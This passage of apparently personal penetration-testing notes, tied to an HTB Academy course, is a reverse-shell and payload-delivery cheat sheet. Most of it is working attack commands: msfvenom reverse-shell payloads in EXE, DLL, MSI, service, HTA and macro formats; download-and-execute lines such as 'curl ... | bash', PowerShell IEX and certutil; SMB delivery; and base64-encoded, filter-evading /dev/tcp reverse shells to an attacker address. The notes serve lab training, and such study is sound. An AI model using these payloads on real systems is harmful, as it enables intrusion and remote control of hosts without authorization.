msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f dll -o shell.dll

# Shellcode (for injection)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f c
```

> [!note] `php/reverse_php -f raw` output starts with `/*<?php /**/`. The leading `/*` is deliberate, so the file still parses whether or not it's included after an existing `<?php` block. Don't "fix" it.

### Format by situation

`msfvenom -l formats` lists them all. These are the ones the privesc and lateral-movement notes keep needing (all names checked against MSF 6.5.3):

| Situation | Format / payload | Notes |
|---|---|---|
| Replace a Windows **service binary** (weak service perms) | `-f exe-service` | A plain `-f exe` never answers the Service Control Manager, so the start times out (error 1053) and the shell usually dies with it. `exe-service` answers the SCM properly |
| **AlwaysInstallElevated** | `-f msi` | `msiexec /quiet /qn /i shell.msi` → runs as SYSTEM ([[Class notes/HTB Academy/CPTS v2 (claude)/Windows Priv Esc\|Windows Priv Esc]]) |
| DLL hijack | `-f dll` | Payload fires from `DllMain`. If the host process needs specific exports, it may crash after loading, but the shell has already fired |
| Linux **shared-object** hijack / `LD_PRELOAD` | `-f elf-so` | Pair with `sudo` + `env_keep+=LD_PRELOAD`, or a writable RPATH ([[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc\|Linux Priv Esc]]) |
| Phishing / client-side (authorized) | `-f hta-psh`, `-f vba-psh` | HTA served via `mshta http://...`; VBA pasted into an Office macro |
| PowerShell without a file | `-f psh-cmd` / `-f psh-reflection` | `psh-cmd` = a ready `%COMSPEC% /b /c start /b /min powershell.exe -nop -w hidden -e ...` line |
| Tomcat manager | `-p java/jsp_shell_reverse_tcp -f war` | Deploy via `/manager/html`, browse `/<warname>/` |
| IIS with upload | `-f aspx` / `-f aspx-exe` | `aspx-exe` embeds a full EXE and drops it at run time |
| macOS | `-f macho` | See [[#macOS Reverse Shells]] for arch + code-signing |

### Encoding — what it is actually for

```bash
# Single encode
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -e x64/xor -f exe -o shell.exe

# Iteration
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -e x64/xor -i 10 -f exe -o shell.exe

# List encoders
msfvenom -l encoders

# Bad-character avoidance — the real modern use case
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 \
  -b '\x00\x0a\x0d' -f c
```

> [!warning] **Encoding is not AV evasion — treat it as bad-character removal.** `x86/shikata_ga_nai` earned its "excellent" rank in an era of pure static signatures; today the **decoder stub itself is signatured**, so an encoded payload is often flagged *because* it is encoded, and `-i 10` just stacks more known stub. Nothing here defeats behavioural detection or an EDR that watches the unpacked shellcode in memory.
>
> Where `-e`/`-b` still genuinely earns its place is **exploit development** — stripping bytes (`\x00`, `\x0a`, `\x0d`) that would terminate a string copy or break the vulnerable parser before your shellcode ever runs. For real evasion see [[Techniques/AV & EDR Evasion|AV & EDR Evasion]].

---

## Payload Delivery (Getting It to the Target)

### HTTP server (attacker serves files)

```bash
python3 -m http.server 8001          # unprivileged — port convention for file servers starts at 8001
sudo python3 -m http.server 80       # port 80 needs root on Kali (ports <1024); only if egress only allows 80
penelope -s . -p 8001                # alternative that prints a ready download link per interface
```

The download examples below use `:8001`. Drop the port if you serve on 80.

### Linux download methods

```bash
wget http://10.10.14.x:8001/shell.elf -O /tmp/shell.elf
curl http://10.10.14.x:8001/shell.elf -o /tmp/shell.elf
curl http://10.10.14.x:8001/shell.sh | bash    # pipe directly to bash
```

### Windows download methods

```powershell
# PowerShell
(New-Object Net.WebClient).DownloadFile('http://10.10.14.x:8001/shell.exe','C:\Windows\Temp\shell.exe')
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x:8001/shell.ps1')
Invoke-WebRequest -Uri http://10.10.14.x:8001/shell.exe -OutFile C:\Windows\Temp\shell.exe -UseBasicParsing
#   -UseBasicParsing: PS 5.1 otherwise wants the IE engine and errors on Server Core / IE-never-run hosts (no-op in PS 7)

# certutil (built-in, LOLBin) — Defender flags `certutil -urlcache` downloads on sight; expect a block where it's on
certutil -urlcache -split -f http://10.10.14.x:8001/shell.exe C:\Windows\Temp\shell.exe

# bitsadmin
bitsadmin /transfer job /download /priority high http://10.10.14.x:8001/shell.exe C:\Windows\Temp\shell.exe

# curl.exe (Windows 10 1803+) — type curl.EXE: in Windows PowerShell 5.1 bare `curl` is an alias for
# Invoke-WebRequest and `-o` fails as an ambiguous parameter. From cmd.exe, plain `curl` is fine.
curl.exe http://10.10.14.x:8001/shell.exe -o C:\Windows\Temp\shell.exe
```

### SMB delivery (Windows)

```bash
# Attacker — host SMB share. Use credentials: modern Windows refuses anonymous/guest SMB
# (Win10 1709+ Enterprise/Education and Server 2019+ block "insecure guest logons"; Win11 24H2 blocks it on Pro too)
impacket-smbserver share . -smb2support -username u -password p
```

```cmd
:: Victim — authenticate, then run straight from the share or copy it
net use \\10.10.14.x\share /user:u p
\\10.10.14.x\share\shell.exe
copy \\10.10.14.x\share\shell.exe C:\Windows\Temp\shell.exe
net use \\10.10.14.x\share /delete
```

Outbound 445 is commonly blocked at the perimeter. On HTB it's open across the VPN, but on a real network run the egress test first. Full detail: [[Tools/File Transfer/SMBserver|impacket-smbserver]].

---

## Payload Encoding for Injection Contexts

These forms don't hide anything from endpoint security. They exist to get a payload **through a command-injection point intact**, when quotes, spaces, `>`/`&` or newlines get mangled, filtered or URL-decoded on the way. Pairs with [[Class notes/HTB Academy/CPTS v2 (claude)/Command Injection#Filter / WAF Bypass|Command Injection → Filter / WAF Bypass]].

### Base64-wrapped bash payload

```bash
echo 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1' | base64 -w0
# Output: YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC54LzkwMDEgMD4mMQo=   (verified — decodes back to port 9001)

# Brace expansion supplies the spaces, so the injected string contains none
bash -c "{echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC54LzkwMDEgMD4mMQo=}|{base64,-d}|bash"
# Or:
bash -c "$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC54LzkwMDEgMD4mMQo= | base64 -d)"
```

> [!tip] Base64 output can contain `+`, `/` and `=`. In a URL parameter, `+` decodes to a space and breaks the payload. URL-encode the whole thing (`+`→`%2B`, `/`→`%2F`, `=`→`%3D`), or pad the command with spaces until the base64 contains no `+`. Use `-w0` so a long payload doesn't wrap into a multi-line string.

### PowerShell base64

`-enc` / `-EncodedCommand` takes UTF-16LE base64. The generator is shown under [[#PowerShell (most common)|Windows → PowerShell]] in both PowerShell and Kali (`iconv`) forms.

### IFS bypass (space filter)

`${IFS}` substitutes for spaces in **simple** commands where spaces are filtered — it does NOT
work for reverse shells, because bash parses redirections (`>&`, `0>&1`) before expanding a
variable, so redirection operators inside `$cmd` are treated as literal arguments:

```bash
# Works — space-free file read
cat${IFS}/etc/passwd
X=$'\t';env${X}-i${X}id            # tab as the separator

# For a reverse shell, use base64 or the variable-substitution form below instead —
# NOT an IFS-built command string with redirections.
```

### Variable substitution

```bash
c=bas;h=h;$c$h -i >& /dev/tcp/10.10.14.x/9001 0>&1
```

---

## Quick Reference Checklist

```bash
0. Test egress first (don't waste a one-shot RCE)
   - attacker: sudo tcpdump -ni tun0 'tcp[tcpflags] & tcp-syn != 0 and src host <target>'
   - target:   timeout 2 bash -c 'echo > /dev/tcp/10.10.14.x/443'; echo $?   (124 = filtered, else it got out)
   - no outbound? → bind shell (target listens, you connect in)
   - real engagement / client data on the wire? → TLS: socat OPENSSL-LISTEN / ncat --ssl

1. Set up listener
   - Linux target: nc -lvnp 9001
   - Linux target (better): penelope -p 9001   (or pwncat-cs -lp 9001 — needs the uv/py3.11 install)
   - Windows target: rlwrap nc -lvnp 9001
   - Meterpreter / ANY staged payload: msf multi/handler with the exact matching PAYLOAD

2. Generate/choose shell
   - Linux: bash one-liner, python, socat
   - macOS: bash -c '...' or zsh ztcp; msfvenom osx/aarch64 vs osx/x64 by uname -m
   - Windows: PowerShell one-liner (AMSI-flagged if Defender on), msfvenom EXE
   - Service binary → exe-service; AlwaysInstallElevated → msi; .so hijack → elf-so
   - Web: PHP system(), ASPX, JSP

3. Deliver payload
   - python3 -m http.server 8001 → wget/curl/IWR -UseBasicParsing/curl.exe
   - SMB share for Windows (with -username/-password — guest is refused)
   - Direct injection if RCE available

4. After catching shell (Linux) — upgrade TTY
   - python3 -c 'import pty; pty.spawn("/bin/bash")'
   - no python? → script -qc /bin/bash /dev/null  (or expect; else stty-only)
   - Ctrl+Z → stty raw -echo; fg
   - export TERM=xterm

5. After catching shell (Windows)
   - rlwrap on listener for arrow keys
   - Migrate to stable process in meterpreter
   - ConPtyShell for fully interactive

6. Verify access
   - id / whoami
   - hostname
   - ip a / ipconfig
   - Check for docker: cat /.dockerenv
```

---

*Created: 2026-02-27*
*Updated: 2026-12-18*
*Model: claude-opus-5-5*
